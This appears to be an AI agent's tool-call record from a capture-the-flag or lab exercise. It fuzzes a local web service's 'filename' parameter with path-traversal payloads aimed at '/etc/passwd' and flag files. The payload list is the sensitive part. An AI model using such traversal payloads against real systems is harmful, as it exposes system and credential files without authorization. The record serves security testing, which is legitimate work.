# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"max-body-size":2048,"max-requests":6,"query":{"filename":"{{params(p)}}"},"timeout":10,"url":"http://127.0.0.1:32926/resource","variables":{"p":["css/bootstrap.min.css","../../../../etc/passwd","../../../../../etc/passwd","/etc/passwd","../../../../flag","../../../../flag.txt"]}},"identifier":"test_resource_filename_traversal"}
```

